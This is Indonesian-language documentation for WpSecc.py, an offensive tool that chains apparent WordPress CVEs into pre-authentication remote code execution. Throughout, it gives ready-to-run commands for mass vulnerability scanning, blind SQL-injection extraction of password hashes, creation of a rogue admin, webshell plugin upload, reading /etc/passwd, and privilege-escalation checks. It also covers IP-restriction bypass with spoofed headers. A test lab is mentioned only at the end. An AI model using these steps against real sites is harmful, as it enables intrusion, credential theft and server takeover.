# WpSecc — Dokumentasi Tool

> **Versi:** 1.0 (merged)
> **Author:** Ka01nq || Fsociety
> **File:** `WpSecc.py` — 1973 baris Python 3
> **Fitur:** WordPress exposure scanner + blind SQLi + admin creation + RCE + root prerequisite check

---

## Daftar Isi

1. [Ringkasan](#ringkasan)
2. [Arsitektur & Cara Kerja](#arsitektur--cara-kerja)
3. [Vulnerabilitas yang Dieksploitasi](#vulnerabilitas-yang-dieksploitasi)
4. [Mode Operasi](#mode-operasi)
5. [Kelas-Kelas Inti](#kelas-kelas-inti)
6. [Pipeline Serangan Lengkap (Pre-Auth RCE)](#pipeline-serangan-lengkap-pre-auth-rce)
7. [Opsi CLI & Contoh Penggunaan](#opsi-cli--contoh-penggunaan)
8. [Pengaturan Header Custom (-H)](#pengaturan-header-custom-h)
9. [Alur Kerja per Mode](#alur-kerja-per-mode)
10. [Struktur File](#struktur-file)
11. [Keterbatasan & Catatan Lab](#keterbatasan--catatan-lab)

---

## Ringkasan


| Mode | Fungsi |
|------|--------|
| `--scan` | Fingerprint + deteksi batch route-confusion |
| `--check` | Konfirmasi blind SQLi (content-based + time-based) |
| `--dump` | Dump data via content-based blind SQLi |
| `--read` | Ekstrak data via time-based blind SQLi |
| `--sqli` | Direct author__not_in blind SQLi (CVE-2026-60137) |
| `--shell` | RCE via admin plugin upload (Post-Auth) |
| `--rce` | Pre-Auth RCE tanpa credential (Full chain) |
| `--root-prereq` | Cek apakah shell bisa di-escalate ke root |

**Dependency:** Tidak ada — murni Python 3 stdlib (`urllib`, `json`, `ssl`, `hashlib`, dll).

---

## Arsitektur & Cara Kerja

### Alur Umum

```
User → CLI (argparse) → Mode Handler (cmd_*) → Client → Target WordPress
                                    ↓
                          SQLi Engine / AdminCreator / PreAuthRCE
                                    ↓
                          Output: data, shell, atau status
```

WpSecc bekerja dalam lapisan:

1. **Transport Layer** (`Client`, `DirectClient`) — Mengirim request HTTP ke target, menangani redirect POST, TLS, proxy, cookie, dan custom header.
2. **SQLi Engine Layer** (`ContentBlindSQLi`, `TimeBlindSQLi`, `DirectBlindSQLi`, `UnionSQLi`) — Mengeksekusi SQL injection menggunakan berbagai oracle (content, time, boolean, UNION).
3. **Exploitation Layer** (`AdminCreator`, `AdminSession`, `PreAuthRCE`) — Mengubah akses SQLi menjadi akses admin lalu RCE.
4. **Command Layer** (`cmd_*` functions) — Orkestrasi seluruh pipeline untuk setiap mode.

### Transport: Client vs DirectClient

| | `Client` | `DirectClient` |
|---|---|---|
| **Endpoint** | Batch route (`/wp/v2/batch`) | Custom facilitating endpoint |
| **Payload** | Batch array JSON ke REST API | Query parameter langsung ke sink |
| **Vulnerabilitas** | CVE-2026-63030 (route confusion) | CVE-2026-60137 (author__not_in) |
| **WordPress** | 6.9.x | 6.8.x (plugin/theme forwarding) |
| **Header custom** | Via `-H` flag | Via `-H` flag |

Keduanya mendukung:
- Custom header (`-H "Authorization: Bearer xxx"`)
- HTTP proxy (`--proxy`)
- TLS tanpa verifikasi sertifikat (self-signed/lab environments)
- Timeout configurable

---

## Vulnerabilitas yang Dieksploitasi

### CVE-2026-63030 — Batch Route Confusion (Pre-Auth)

**Target:** WordPress 6.9.x

**Bug:** REST API batch endpoint (`/wp/v2/batch`) melakukan normalisasi path secara keliru. Ketika path dimulai dengan `///` (triple slash), parser internal WordPress kebingungan dan mengizinkan metode yang seharusnya memerlukan autentikasi.

**Cara kerja WpSecc memanfaatkannya:**
1. Kirim request batch dengan path `"///"` dan method `"POST"` ke `/wp/v2/batch`
2. Batch router salah parse → izinkan akses ke endpoint terproteksi
3. Response berisi marker seperti `parse_path_failed`, `block_cannot_read`, atau `rest_batch_not_allowed`
4. Marker ini dikonfirmasi oleh `Client.confusion()`

### CVE-2026-60137 — author__not_in SQLi (Pre-Auth)

**Target:** WordPress 6.8.x (dengan plugin/theme yang mem-forward parameter)

**Bug:** Parameter `author__not_in` yang dikirim via query string tidak di-cast ke integer oleh beberapa plugin/theme. Ketika sampai ke `WP_Query`, nilai string masuk langsung ke SQL tanpa sanitasi.

**Cara kerja WpSecc memanfaatkannya:**
1. Kirim `author__not_in=SLEEP(5)` ke facilitating endpoint
2. Jika response delay 5 detik → SQLi terkonfirmasi (time-based)
3. Atau gunakan `--true-contains` untuk boolean oracle yang lebih cepat
4. Ekstrak version, database, user, password hash via blind extraction

---

## Mode Operasi

### 1. `--scan` — Exposure Scanner

```
python3 WpSecc.py --scan target.com -f hosts.txt -j
```

**Cara kerja:**
- Kirim batch request ke `/wp/v2/batch` dengan payload deteksi
- Cari marker `parse_path_failed`, `block_cannot_read`, `rest_batch_not_allowed`
- Jika marker ditemukan → target terpapar batch route confusion
- Mendukung scan massal dengan `-f hosts.txt` dan multi-thread `-t 20`
- Output JSON dengan `-j`

### 2. `--check` — Konfirmasi SQLi

```
python3 WpSecc.py --check http://target.com
```

**Cara kerja:**
- Menguji content-based oracle: kirim payload true/false, bandingkan response
- Menguji time-based oracle: kirim `SLEEP(n)`, ukur latency
- Jika salah satu oracle merespons → SQLi terkonfirmasi
- Juga cek batch route-confusion markers

### 3. `--dump` — Content-Based Blind SQLi

```
python3 WpSecc.py --dump http://target.com
python3 WpSecc.py --dump http://target.com --query "SELECT @@version"
```

**Cara kerja:**
- Extract data char-by-char menggunakan content-based oracle
- Bandingkan response body untuk true/false conditions
- Default: ekstrak version, db user, database name, user:password hash
- Custom query dengan `--query`

### 4. `--read` — Time-Based Blind SQLi

```
python3 WpSecc.py --read http://target.com --preset users
```

**Cara kerja:**
- Extract data dengan mengukur waktu response
- Kirim `IF(ascii(substring(({query}),{pos},1))>{mid},{sleep},0)` berulang
- Gunakan binary search untuk efisiensi
- Preset: `version`, `database`, `db_user`, `users`, `siteurl`
- Custom expression dengan `--expr`

### 5. `--sqli` — Direct author__not_in SQLi

```
python3 WpSecc.py --sqli http://target.com \
  --endpoint "/?shop_page=1" \
  --param "author_not_in" \
  --true-contains "flag"
```

**Cara kerja:**
- Menggunakan `DirectClient` langsung ke facilitating endpoint
- Parameter dikirim via query string, bukan batch route
- Mendukung **boolean mode** (cepat) dan **time-based mode** (default)
- Boolean mode: `--true-contains "substring"` → cari substring di response
- Time-based mode: `author__not_in=SLEEP(5)` → ukur delay
- Otomatis ekstrak: version, db_user, database, siteurl, user:password hash

### 6. `--shell` — Post-Auth RCE via Plugin Upload

```
python3 WpSecc.py --shell http://target.com --user admin --password "pass123" --cmd id
```

**Cara kerja:**
1. Login ke WordPress dashboard via `/wp-login.php`
2. Upload plugin PHP palsu yang berisi webshell
3. Plugin diaktifkan → endpoint RCE tersedia
4. Eksekusi command via webshell
5. Bersihkan plugin setelah selesai (kecuali `--no-cleanup`)
6. Mode interaktif dengan `-i`

### 7. `--rce` — Pre-Auth RCE (Full Chain)

```
python3 WpSecc.py --rce http://target.com --cmd id
python3 WpSecc.py --rce http://target.com -i
```

**Cara kerja:**
1. **AdminCreator** membuat admin baru tanpa credential:
   - Gunakan UNION SQLi untuk membuat fake post
   - Poison Customizer changeset via `_PoisonGraph`
   - Exploit oEmbed cache → register admin user via REST API
2. **AdminSession** login dengan admin baru
3. Upload plugin webshell → eksekusi command
4. Full chain dari unauthenticated → RCE tanpa password

### 8. `--root-prereq` — Root Prerequisite Check

```
python3 WpSecc.py --root-prereq http://target.com --user admin --password "pass"
```

**Cara kerja:**
- Jalankan serangkaian diagnostic command untuk cek privilege escalation paths:
  - `whoami` — user saat ini
  - `id` — groups
  - `uname -a` — kernel version
  - `sudo -n true` — sudo tanpa password
  - `find / -perm -4000` — SUID binaries
  - `cat /proc/1/cgroup` — container detection
  - `test -f /.dockerenv` — Docker env check

---

## Kelas-Kelas Inti

### Transport

| Kelas | Fungsi |
|-------|--------|
| `Resp` | Dataclass: status, elapsed, body. Method `json()` |
| `Client` | REST API client untuk batch route. Mendukung proxy, TLS, custom headers, POST redirect handling |
| `DirectClient` | Direct HTTP client untuk facilitating endpoint. Mendukung boolean & time oracle |

### SQLi Engine

| Kelas | Oracle | Kelebihan |
|-------|--------|-----------|
| `ContentBlindSQLi` | Content comparison | Cepat, tidak butuh waktu |
| `TimeBlindSQLi` | SLEEP response delay | Bekerja tanpa error message |
| `DirectBlindSQLi` | Boolean (true_contains) atau Time | Untuk CVE-2026-60137, langsung ke sink |
| `UnionSQLi` | UNION SELECT | Eksekusi query langsung, butuh jumlah kolom yang tepat |

### Exploitation

| Kelas | Fungsi |
|-------|--------|
| `AdminCreator` | Membuat admin baru tanpa credential via UNION SQLi + Customizer poison |
| `_PoisonGraph` | Merancang changeset graph untuk Customizer exploit |
| `AdminSession` | Login ke dashboard, upload plugin, jalankan command |
| `PreAuthRCE` | Full chain: SQLi → admin creation → plugin upload → RCE |
| `CreatedAdmin` | Dataclass: username, password, email, admin_id |

---

## Pipeline Serangan Lengkap (Pre-Auth RCE)

Berikut alur lengkap ketika menjalankan `--rce`:

```
STEP 1: AdminCreator.create()
  ├── UnionSQLi → recover table prefix (wp_)
  ├── UNION SELECT → find existing admin user ID
  ├── Generate 3 loopback URLs untuk oEmbed seed
  ├── Buat post berisi [embed] shortcodes
  ├── Cache oEmbed via REST API
  ├── Recover 3 oEmbed cache IDs
  └── _PoisonGraph → generate 7 post rows untuk Customizer exploit

STEP 2: Client.render_union(rows, tail=[...])
  ├── Kirim batch request berisi 7+2 posts
  ├── Batch route confusion → bypass autentikasi
  ├── Customizer changeset terpoison
  ├── Admin user baru ter-register via /wp/v2/users
  └── Return: CreatedAdmin(username, password, email, admin_id)

STEP 3: AdminSession.login(user, pw)
  ├── GET /wp-login.php (ambil nonce)
  ├── POST login credentials
  ├── Cookie-based session aktif
  └── Return: True jika login berhasil

STEP 4: AdminSession.upload_plugin(shell_code)
  ├── GET /plugin-install.php?tab=upload (ambil nonce)
  ├── POST plugin ZIP via multipart/form-data
  ├── Plugin activate → webshell endpoint aktif
  └── Return: URL webshell

STEP 5: AdminSession.run_cmd(cmd)
  ├── POST ke webshell endpoint
  ├── Execute system command
  └── Return: command output
```

---

## Opsi CLI & Contoh Penggunaan

### Scan Massal
```bash
python3 WpSecc.py --scan -f targets.txt -t 20 -j -o results.json
```

### Check SQLi
```bash
python3 WpSecc.py --check http://localhost:8080
```

### Dump Data (semua user)
```bash
python3 WpSecc.py --dump http://localhost:8080
```

### Dump Custom Query
```bash
python3 WpSecc.py --dump http://localhost:8080 --query "SELECT option_value FROM wp_options WHERE option_name='siteurl'"
```

### Read dengan Preset
```bash
python3 WpSecc.py --read http://localhost:8080 --preset users
python3 WpSecc.py --read http://localhost:8080 --preset version
python3 WpSecc.py --read http://localhost:8080 --preset database
```

### Direct SQLi (CVE-2026-60137)
```bash
# Boolean mode (cepat)
python3 WpSecc.py --sqli http://target.com \
  --endpoint "/?shop_page=1" \
  --param "author_not_in" \
  --true-contains "Welcome"

# Time-based mode (default)
python3 WpSecc.py --sqli http://target.com \
  --endpoint "/?some_route=1" \
  --param "author_not_in" \
  --delay 2 --repeats 3
```

### Shell (Post-Auth)
```bash
python3 WpSecc.py --shell http://target.com \
  --user admin --password "pass123" \
  --cmd "cat /etc/passwd"
```

### RCE (Pre-Auth)
```bash
# Single command
python3 WpSecc.py --rce http://target.com --cmd id

# Interactive
python3 WpSecc.py --rce http://target.com -i
```

### Root Check
```bash
python3 WpSecc.py --root-prereq http://target.com \
  --user admin --password "pass123"
```

### Dengan Custom Header
```bash
python3 WpSecc.py --rce http://target.com \
  -H "Authorization: Bearer eyJhb..." \
  -H "X-Custom-Header: value" \
  --cmd id
```

### Dengan Proxy
```bash
python3 WpSecc.py --dump http://target.com \
  --proxy http://127.0.0.1:8080
```

---

## Pengaturan Header Custom (-H)

Flag `-H` / `--header` dapat diulang untuk menambahkan multiple headers ke **semua mode**:

```bash
python3 WpSecc.py --sqli http://target.com \
  -H "Authorization: Bearer token123" \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "Cookie: session=abc" \
  --endpoint "/?page=1" --param "author_not_in"
```

**Cara kerja internal:**
1. Argparse mengumpulkan semua `-H` ke list `args.header`
2. `_parse_headers()` mengonversi `["Key: Value", ...]` → `{"Key": "Value", ...}`
3. Dict headers diteruskan ke `Client(headers=...)` atau `DirectClient(headers=...)`
4. Di `_raw()`, extra headers di-merge ke request headers via `req.add_header()`

**Kapan perlu:**
- Target membutuhkan authentication header
- Bypass IP restriction dengan `X-Forwarded-For`
- Session cookie untuk target yang partially authenticated
- Custom headers yang diminta oleh plugin/theme facilitating endpoint

---

## Alur Kerja per Mode

### `--scan`

```
Input: target URL atau file hosts.txt
  ↓
Client.confusion()
  ├── POST /wp/v2/batch dengan _PRIMER payload
  ├── Cari marker codes dalam response
  └── Return True/False
  ↓
Output: "batch route-confusion markers present" / "not detected"
```

### `--check`

```
Input: target URL
  ↓
Client.confusion() → cek markers
  ↓
ContentBlindSQLi.confirm()
  ├── Kirim payload true → simpan response
  ├── Kirim payload false → bandingkan
  └── Return True jika berbeda
  ↓
TimeBlindSQLi.confirm()
  ├── Kirim SLEEP(0) → ukur baseline
  ├── Kirim SLEEP(5) → ukur delay
  └── Return True jika delay >= 5 detik
  ↓
Output: "blind SQLi CONFIRMED" + oracle type
```

### `--sqli`

```
Input: target URL + endpoint + param
  ↓
DirectClient(url, endpoint, param, true_contains)
  ↓
DirectBlindSQLi.confirm()
  ├── Boolean mode: author__not_in=999999 UNION SELECT 1→cek true_contains
  ├── Time mode: author__not_in=SLEEP(5)→cek delay
  └── Return True/False
  ↓
DirectBlindSQLi.extract("SELECT @@version")
  ├── length("SELECT LENGTH((@@version))")
  └── For each pos: extract("SELECT ASCII(SUBSTRING((@@version),{pos},1))")
  ↓
Repeat untuk: database, user, siteurl, users table
  ↓
Output: version, db_user, database, siteurl, user:hash
```

### `--rce` (Pre-Auth)

```
Input: target URL
  ↓
PreAuthRCE.run(cmd)
  ├── AdminCreator.create() → CreatedAdmin
  │     ├── UnionSQLi → recover prefix
  │     ├── Find admin ID
  │     ├── Seed oEmbed cache
  │     └── Poison Customizer changeset
  ├── AdminSession.login(user, pw)
  ├── AdminSession.upload_plugin()
  └── AdminSession.run_cmd(cmd)
  ↓
Output: command execution result
```

---

## Struktur File

```
WpSecc.py (1973 baris)
│
├── Imports & Constants (baris 1-60)
│   ├── UA, TIMEOUT, DEFAULT_DELAY, _PRIMER, _MARKER_CODES
│   └── Oemdes, marker codes, primer payload
│
├── Helper Functions (baris 60-153)
│   ├── _vkey() — version key parsing
│   ├── _hex() — string to hex encoding
│   ├── _post_row() — generate batch post row
│   ├── _prog(), _clear() — progress bar
│   ├── _parse_headers() — convert header list to dict
│   ├── _is_local() — check if URL is localhost
│   ├── _confirm_authorization() — interactive auth prompt
│   ├── banner(), info(), good(), bad(), warn(), show()
│   └── Output helpers
│
├── _KeepPost (baris 154-163)
│   └── HTTP redirect handler yang preserve POST method
│
├── cmd_scan (baris 223-245)
│   └── Scan mode handler
│
├── Client (baris 273-400)
│   ├── __init__(base, timeout, rest_route, proxy, headers)
│   ├── _raw(url, payload) — send POST dengan custom headers
│   ├── render(rows) — render batch request
│   ├── render_union(rows, tail) — render + tail requests
│   ├── rest_get(path, params) — GET REST API
│   ├── confusion() — detect batch route confusion markers
│   └── drop_nonce_url(path) — strip nonce from URL
│
├── DirectClient (baris 402-453)
│   ├── __init__(base_url, endpoint, param, timeout, proxy, headers, true_contains)
│   ├── inject(author_not_in) — send payload to facilitating endpoint
│   └── rows(queries) — multi-query via UNION
│
├── DirectBlindSQLi (baris 455-550)
│   ├── confirm() — verify injection point
│   ├── calibrate() — measure response times
│   ├── extract(query) — extract data via boolean/time oracle
│   ├── length(query) — extract string length
│   └── preset(name) — preset queries (version, database, etc.)
│
├── ContentBlindSQLi (baris 552-589)
│   ├── confirm() — content-based oracle
│   ├── extract(query) — char-by-char extraction
│   └── integer(query) — numeric extraction
│
├── UnionSQLi (baris 590-644)
│   ├── available() — check UNION available
│   ├── extract(query) — direct extraction
│   └── integer(query) — numeric extraction
│
├── TimeBlindSQLi (baris 645-758)
│   ├── calibrate() — baseline latency
│   ├── confirm() — time-based oracle
│   └── extract(query) — binary search extraction
│
├── AdminCreator (baris 766-841)
│   ├── create() — full admin creation pipeline
│   ├── _prefix() — recover table prefix
│   ├── _admin_id() — find existing admin
│   ├── _loopback_urls() — generate oEmbed seed URLs
│   ├── _prime_oembed() — create seed post
│   ├── _oembed_ids() — recover oEmbed cache IDs
│   └── _changeset() — generate Customizer changeset
│
├── _PoisonGraph (baris 844-869)
│   └── rows(changeset, trigger_url) — generate exploit post graph
│
├── AdminSession (baris 872-948)
│   ├── login(user, pw) — authenticate
│   ├── upload_plugin(code) — upload & activate webshell
│   ├── run_cmd(cmd) — execute via webshell
│   ├── _get(), _post(), _get_nonce() — HTTP helpers
│   └── cleanup() — remove webshell plugin
│
├── PreAuthRCE (baris 949-1468)
│   ├── run(cmd) — full pre-auth chain
│   ├── _ensure_admin() — create admin if needed
│   ├── _try_rest_login() — REST API login
│   ├── _try_batch_login() — batch route login
│   └── _shellexec(cmd) — execute via uploaded plugin
│
├── Mode Handlers (baris 1470-1840)
│   ├── cmd_check() — confirm SQLi
│   ├── cmd_read() — time-based extraction
│   ├── cmd_dump() — content-based dump
│   ├── cmd_sqli() — direct author__not_in SQLi
│   ├── cmd_shell() — post-auth RCE
│   ├── cmd_rce() — pre-auth RCE
│   └── cmd_root_prereq() — root prerequisite check
│
├── main() (baris 1846-1973)
│   ├── Argparse setup (mutually exclusive modes)
│   ├── Target resolution
│   └── Handler dispatch
│
└── if __name__ == "__main__": main()
```

---

## Keterbatasan & Catatan Lab

### Lingkungan Pengujian

Tool ini dirancang untuk diuji terhadap **wp2shell lab** (https://github.com/0xsha/wp2shell):

```bash
# Clone lab
git clone https://github.com/0xsha/wp2shell /sdcard/Lab

# Jalankan lab
cd /sdcard/Lab/lab
docker compose -f docker-compose.yml up -d

# Tunggu sampai "LAB READY" muncul di logs
docker compose -f docker-compose.yml logs -f wpcli

# Target: http://localhost:8080
# Admin: admin / Admin!2345
```

**Variants lab:**
- `docker-compose.yml` — WP 6.9.4 + MariaDB 11 (port 8080) — untuk CVE-2026-63030
- `docker-compose.sqli.yml` — WP 6.8.3 (port 8082) — untuk CVE-2026-60137 SQLi-only
- `docker-compose.matrix.yml` — Parameterized untuk cross-version testing

### Catatan Penting

1. **Docker diperlukan** untuk menjalankan lab secara lokal. Tanpa Docker, tool tetap bisa dijalankan tapi butuh target aktif.
2. **`--rce` mode** mencoba membuat admin baru. Jika target sudah patched untuk CVE-2026-63030, mode ini akan gagal.
3. **`--sqli` mode** membutuhkan facilitating endpoint yang vulnerable ke CVE-2026-60137. Tidak semua WordPress instance memiliki endpoint seperti ini.
4. **TLS verification dinonaktifkan** secara default untuk kompatibilitas dengan lab/self-signed certs.
5. **Rate limiting:** Default delay 0.15 detik antar request. Naikkan dengan `--delay` dan `--repeats` jika target sensitif terhadap rate limit.
6. **Post-auth modes** (`--shell`, `--root-prereq`) membutuhkan credential admin yang valid atau keberhasilan pre-auth admin creation.
